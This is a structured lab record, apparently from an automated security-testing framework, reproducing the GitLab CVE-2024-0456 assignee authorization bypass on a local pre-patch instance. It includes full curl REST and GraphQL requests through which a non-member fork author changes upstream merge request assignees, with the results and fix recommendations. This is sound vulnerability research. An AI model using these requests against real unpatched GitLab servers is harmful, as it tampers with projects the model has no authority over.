---
id: E-GL-MR-ASSIGNEE-001-05
title: "Fresh fork-topology CVE-2024-0456 reproduction on CE 16.8.0"
scenario_ref: S-GL-MR-ASSIGNEE-001
objective: >
  Reproduce CVE-2024-0456 from scratch on a clean fork topology: a non-member
  attacker forks a public upstream project, creates a cross-project MR, then
  mutates assignees on the upstream MR via REST (assignee_ids, assignee_id) and
  GraphQL (mergeRequestSetAssignees). Validate all four targeted invariants.
setup:
  env:
    BASE: "http://localhost:8941"
    UPSTREAM_PROJECT_ID: "30"
    UPSTREAM_PROJECT_PATH: "upstream_owner_1772453194/cve0456-upstream-1772453194"
    FORK_PROJECT_ID: "31"
    FORK_PROJECT_PATH: "attacker_1772453194/cve0456-upstream-1772453194"
    MR_IID: "1"
    OWNER_ID: "43"
    ATK_ID: "44"
    ROOT_ID: "1"
  preconditions:
    - "GitLab CE 16.8.0-ce.0 (pre-fix for CVE-2024-0456) running at localhost:8941."
    - "Upstream project upstream_owner_1772453194/cve0456-upstream-1772453194 (id 30) is public."
    - "Attacker user attacker_1772453194 (id 44) forked upstream to id 31."
    - "Attacker is NOT a member of upstream (members/all returns only owner id 43)."
    - "Cross-fork MR !1 authored by attacker exists on upstream project 30."
base_setup:
  description: "Read MR assignee state before any mutation (empty assignees expected)."
  actor: "attacker_1772453194 (id 44, non-member of upstream)"
base_action:
  steps:
    - order: 1
      description: "Read MR !1 assignees from attacker context."
      command: 'curl -sS -H "PRIVATE-TOKEN: ${ATK_PAT}" "http://localhost:8941/api/v4/projects/30/merge_requests/1"'
      request:
        method: GET
        path: "/api/v4/projects/30/merge_requests/1"
        headers:
          PRIVATE-TOKEN: "${ATK_PAT}"
base_expected:
  outcome: "MR assignees are empty (no assignee set)."
  status_code: 200
  invariants:
    - invariant: INV-GL-MR-ASSIGNEE-IS-MEMBER
      expected_state: HOLDS
att_setup:
  description: >
    Non-member fork-MR-author mutates assignees via three API surfaces:
    assignee_ids (REST PUT), deprecated assignee_id (REST PUT), and GraphQL
    mergeRequestSetAssignees.
  actor: "attacker_1772453194 (id 44, non-member of upstream)"
att_action:
  steps:
    - order: 1
      description: "REST PUT assignee_ids=[1] (root user, arbitrary target)."
      command: 'curl -sS -H "PRIVATE-TOKEN: ${ATK_PAT}" -H "Content-Type: application/json" -X PUT "http://localhost:8941/api/v4/projects/30/merge_requests/1" -d ''{"assignee_ids":[1]}'''
      request:
        method: PUT
        path: "/api/v4/projects/30/merge_requests/1"
        headers:
          PRIVATE-TOKEN: "${ATK_PAT}"
          Content-Type: "application/json"
        body:
          assignee_ids:
            - 1
    - order: 2
      description: "Verify from owner context that assignee persisted."
      command: 'curl -sS -H "PRIVATE-TOKEN: ${OWNER_PAT}" "http://localhost:8941/api/v4/projects/30/merge_requests/1"'
      request:
        method: GET
        path: "/api/v4/projects/30/merge_requests/1"
        headers:
          PRIVATE-TOKEN: "${OWNER_PAT}"
    - order: 3
      description: "REST PUT deprecated assignee_id=43 (owner user)."
      command: 'curl -sS -H "PRIVATE-TOKEN: ${ATK_PAT}" -H "Content-Type: application/json" -X PUT "http://localhost:8941/api/v4/projects/30/merge_requests/1" -d ''{"assignee_id":43}'''
      request:
        method: PUT
        path: "/api/v4/projects/30/merge_requests/1"
        headers:
          PRIVATE-TOKEN: "${ATK_PAT}"
          Content-Type: "application/json"
        body:
          assignee_id: 43
    - order: 4
      description: "GraphQL mergeRequestSetAssignees with root username."
      command: >
        curl -sS -H "Authorization: Bearer ${ATK_PAT}" -H "Content-Type: application/json"
        -X POST "http://localhost:8941/api/graphql"
        --data '{"query":"mutation($input: MergeRequestSetAssigneesInput!){
        mergeRequestSetAssignees(input: $input) { mergeRequest { iid assignees { nodes { id username } } } errors }}",
        "variables":{"input":{"projectPath":"upstream_owner_1772453194/cve0456-upstream-1772453194",
        "iid":"1","assigneeUsernames":["root"],"operationMode":"REPLACE"}}}'
      request:
        method: POST
        path: "/api/graphql"
        headers:
          Authorization: "Bearer ${ATK_PAT}"
          Content-Type: "application/json"
    - order: 5
      description: "Final owner-context verification of persisted assignee state."
      command: 'curl -sS -H "PRIVATE-TOKEN: ${OWNER_PAT}" "http://localhost:8941/api/v4/projects/30/merge_requests/1"'
      request:
        method: GET
        path: "/api/v4/projects/30/merge_requests/1"
        headers:
          PRIVATE-TOKEN: "${OWNER_PAT}"
att_expected:
  outcome: "All assignee mutations should be rejected (non-member has no assignee authority)."
  invariants:
    - invariant: INV-GL-MR-ASSIGNEE-IS-MEMBER
      expected_state: HOLDS
    - invariant: INV-GL-MR-ASSIGNEE-HAS-ACCESS
      expected_state: HOLDS
    - invariant: INV-GL-MR-ASSIGN-AUTHZ
      expected_state: HOLDS
    - invariant: INV-GL-API-UI-PARITY
      expected_state: HOLDS
observations:
  executed_at: "2026-03-02T17:45:00+05:30"
  environment: "Docker target gitlab-cve-2024-0456-prepatch (gitlab/gitlab-ce:16.8.0-ce.0). Fresh users and project created for this execution."
  base_results:
    success: true
    status_code: 200
    response_body: "MR !1 assignees were [] before attack."
  att_results:
    assignee_ids_update:
      status_code: 200
      response_body: "assignees became [{id:1, username:root}]. Mutation accepted and persisted."
    owner_verification_1:
      status_code: 200
      response_body: "Owner confirms assignees=[{id:1, username:root}] on upstream MR."
    deprecated_assignee_id_update:
      status_code: 200
      response_body: "assignees changed to [{id:43, username:upstream_owner_1772453194}]. Deprecated param also accepted."
    graphql_set_assignees:
      status_code: 200
      response_body: "GraphQL returned no errors. mergeRequest.assignees.nodes=[{id:gid://gitlab/User/1, username:root}]."
    final_owner_verification:
      status_code: 200
      response_body: "Final state: assignees=[{id:1, username:root}], author={id:44, username:attacker_1772453194}."
  delta:
    summary: >
      Baseline shows empty assignees. All three attack surfaces (assignee_ids,
      assignee_id, GraphQL mergeRequestSetAssignees) accepted the non-member
      fork-author's mutation and persisted arbitrary assignees on the upstream MR.
      No rejection, no error, no authorization check observed.
    differences:
      - aspect: "Assignee state transition (assignee_ids)"
        baseline: "assignees []"
        attack: "assignees [{id:1, username:root}]"
        significance: "Non-member successfully mutated upstream MR assignee via assignee_ids."
      - aspect: "Assignee state transition (deprecated assignee_id)"
        baseline: "assignees [{id:1}] (from prior step)"
        attack: "assignees [{id:43, username:upstream_owner_1772453194}]"
        significance: "Deprecated assignee_id parameter also bypasses authorization."
      - aspect: "GraphQL mutation"
        baseline: "not applicable"
        attack: "GraphQL returned empty errors array and set assignee to root."
        significance: "GraphQL mergeRequestSetAssignees also vulnerable in fork-author context."
      - aspect: "Authorization signal"
        baseline: "N/A (read-only)"
        attack: "HTTP 200 with successful state change on all mutation paths."
        significance: "No 403/400/error returned. Authorization check completely absent."
    invariant_states:
      - invariant: INV-GL-MR-ASSIGNEE-IS-MEMBER
        state: VIOLATED
        evidence: "Non-member attacker (id 44) assigned root (id 1) who is not a member of upstream project 30."
      - invariant: INV-GL-MR-ASSIGN-AUTHZ
        state: VIOLATED
        evidence: "Non-member fork author's PUT/GraphQL mutation returned 200 and changed assignee state on upstream MR."
      - invariant: INV-GL-MR-ASSIGNEE-HAS-ACCESS
        state: VIOLATED
        evidence: "Arbitrary user (root) was assigned to upstream MR without any access validation."
      - invariant: INV-GL-API-UI-PARITY
        state: VIOLATED
        evidence: "UI restricts assignee dropdown to project members; API accepted arbitrary user IDs from non-member actor."
verdict:
  result: VIOLATION_CONFIRMED
  summary: >
    CVE-2024-0456 reproduced on fresh CE 16.8.0 fork topology. Non-member
    fork-MR-author successfully set arbitrary assignees on upstream MR via
    all three API surfaces (assignee_ids, assignee_id, GraphQL). All four
    targeted invariants are VIOLATED. Authorization gate for assignee mutation
    is missing in the fork-author context.
  confidence: HIGH
  recommendations:
    - "All three API surfaces require a membership check on the target project before accepting assignee mutations."
    - "Fork-author MR write permission should not extend to assignee/reviewer/approver mutations."
    - "Compare with E-001/02/03 which show enforcement when a project member is the actor — the gap is specific to non-member fork authors."
status: DRAFT
version: "0.1.0"
---

## Execution Summary

This exploration executes S-GL-MR-ASSIGNEE-001 against a live GitLab CE 16.8.0 (pre-patch)
instance using the **fork-topology attack vector**: a non-member attacker forks a public
upstream project, creates a cross-project MR, then uses the API to mutate assignees on the
upstream MR.

### Key Differentiator from E-001/02/03

Previous explorations (E-001 through E-003) used a **project member** as the actor trying
to assign a non-member — those correctly showed ENFORCEMENT_CONFIRMED. The bypass only
manifests when the **non-member fork author** is the actor, because GitLab grants fork
authors write access to MR metadata but fails to gate assignee mutation to target-project
membership.

### Attack Surface Coverage

| Surface | Parameter | Result |
|---------|-----------|--------|
| REST PUT | `assignee_ids=[1]` | **BYPASSED** — assignee set to root |
| REST PUT | `assignee_id=43` | **BYPASSED** — assignee changed to owner |
| GraphQL | `mergeRequestSetAssignees` | **BYPASSED** — no errors, assignee set |

### Comparison with E-004

E-004 previously confirmed this bypass. This execution (E-005) provides:
- Fresh, isolated user/project setup (no residual state from other labs)
- Coverage of all three mutation surfaces including GraphQL (E-004 did not test GraphQL explicitly)
- GraphQL found to be **also vulnerable** (E-004 noted REST-only bypass)
